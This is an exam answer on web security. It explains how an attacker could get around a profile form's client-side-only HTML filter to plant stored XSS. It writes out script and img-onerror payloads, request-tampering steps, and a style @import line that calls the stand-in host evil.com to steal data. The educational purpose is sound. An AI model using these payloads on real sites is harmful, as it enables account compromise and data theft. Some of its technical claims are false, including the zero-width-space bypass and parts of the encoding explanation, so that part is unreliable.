**Answer to Question C.1 – How can Eve still include HTML content in her profile?**  

---  

### 1.  The fundamental weakness  

The only protection mentioned is a *client‑side* script that inspects the text before it is sent to the server.  
A client‑side check has two inherent limitations:

1. **It runs only in the victim’s browser.**  The user (or any attacker) can decide not to execute it – e.g. by disabling JavaScript, by using a browser that does not run the script, or by loading the page from the cache.  
2. **It is not enforced on the server.**  If the server accepts any payload that reaches it, an attacker can craft a request that bypasses the script completely (e.g. with a raw HTTP request, a proxy, or a browser‑dev‑tool edit).  

Therefore the security of the “no‑HTML” policy rests entirely on the honesty of the client, which is a classic *client‑side validation* flaw.

---

### 2.  Practical ways Eve can circumvent the check  

Below are concrete techniques that allow Eve to submit HTML despite the script:

| Technique | Why it works | Steps Eve would follow |
|-----------|--------------|------------------------|
| **a) Disable JavaScript** (or use a “no‑script” browser) | The validation routine is a JavaScript function; if the script never runs, the form is submitted unchanged. | 1. Open the page in a browser with JavaScript disabled (e.g. via `about:config` in Firefox, Chrome’s `--disable-javascript` flag, or a privacy‑focused extension). <br>2. Fill the *about‑me* field with any HTML (e.g. `<img src=x onerror=alert(1)>`). <br>3. Click **Update** – the form is posted directly to the server. |
| **b) Intercept and modify the request** (Burp Suite, OWASP ZAP, cURL, etc.) | The check is performed *before* the HTTP request is generated; by constructing the request manually the attacker bypasses the script entirely. | 1. Open the *edit profile* page normally so the form is rendered. <br>2. Use a proxy (Burp/ZAP) or the browser’s dev‑tools “Network” tab to capture the POST request that would be sent. <br>3. Edit the request body, replacing the `about_me=` value with raw HTML (e.g. `about_me=%3Cscript%3Ealert(1)%3C%2Fscript%3E`). <br>4. Forward the modified request to the server. |
| **c) Use the browser’s developer tools to edit the DOM / form data** | The script runs on the original DOM; after it finishes, the attacker can alter the form fields directly in the page’s memory. | 1. Open the page and let the client‑side validator run (it will block the HTML). <br>2. Open the **Elements** or **Inspector** panel, locate the `<textarea>` or `<input>` that holds the *about‑me* text. <br>3. Manually replace its value with the desired HTML. <br>4. Submit the form (e.g., by pressing **Enter** or clicking the button). The browser sends the edited value, bypassing the original validation. |
| **d) Encode the payload so the validator does not recognise it, but the server later decodes it** | Many naive validators only look for literal `<` and `>` characters. If Eve submits the same characters encoded (e.g. URL‑encoded `%3C` and `%3E`, or HTML entities `&lt;`/`&gt;`) the script may treat them as harmless text, yet the server or a downstream renderer may decode them back to markup. | 1. Write the payload using URL‑encoding: `%3Cscript%3Eevil()%3C%2Fscript%3E`. <br>2. The client‑side script sees no raw `<`/`>` and allows the submission. <br>3. When the server stores the value and later displays it, the browser interprets the decoded characters as markup, resulting in XSS. |
| **e) Exploit a parser discrepancy (e.g., Unicode homoglyphs, zero‑width spaces)** | The validator may operate on a byte‑level check while the HTML renderer normalises Unicode, turning “looks‑like‑<” characters into real `<`. | 1. Insert a zero‑width joiner between the `<` and the rest of the tag: `<​script>` (the invisible character is U+200B). <br>2. The validator (if it simply does `string.includes('<')`) may miss the tag because the character breaks the pattern. <br>3. The browser, after normalising the Unicode string, treats it as a normal `<script>` tag, executing the payload. |
| **f) Use CSS‑based injection (e.g., `<style>@import url('http://evil.com/steal.css');</style>`)** | Some validators only search for *script* tags, not for other elements that can trigger external code execution. | 1. Place a `<style>` block with an `@import` or `url()` that loads a malicious stylesheet. <br>2. The client‑side script may not flag it, yet the browser will fetch the external resource, allowing data exfiltration. |

---

### 3.  Why each method defeats the client‑side check  

* **Disabling JavaScript** removes the validation routine from the execution path; the form behaves like a plain HTML submission.  
* **Intercepting / crafting raw HTTP requests** bypasses the browser’s JavaScript engine altogether – the request reaches the server exactly as Eve wants.  
* **Dev‑tools editing** changes the value *after* the validation has already taken place, so the already‑approved request now carries malicious data.  
* **Encoding tricks** exploit the fact that many simple validators treat encoded characters as literal text; only when the server later decodes them does the markup re‑appear.  
* **Unicode tricks** rely on the validator’s inability to recognise all possible ways of writing the same character, while the HTML parser performs Unicode normalisation and treats the result as markup.  
* **Alternative markup (CSS, SVG, etc.)** widens the attack surface; a validator that only looks for `<script>` will miss other executable vectors.

All of these techniques share the same underlying principle: **the server does not enforce “no HTML”.** Consequently, any client‑side filter can be sidestepped by an attacker who controls the request.

---

### 4.  Conclusion  

Even though *lessfriendly.com* offers a client‑side JavaScript check that rejects HTML, Eve can still embed HTML in her *about‑me* field by:

* disabling or circumventing the JavaScript validator,
* sending a handcrafted HTTP request,
* modifying the form value after validation,
* using encoded or Unicode‑obfuscated representations that the validator does not recognise, or
* employing alternative markup that the validator does not detect.

Because the server accepts whatever reaches it, any of the above methods will store the raw HTML and cause it to be rendered when other users view the profile, thereby reinstating the XSS vulnerability.  

---  

*Prepared for the Network‑Security exam – Question C.1.*
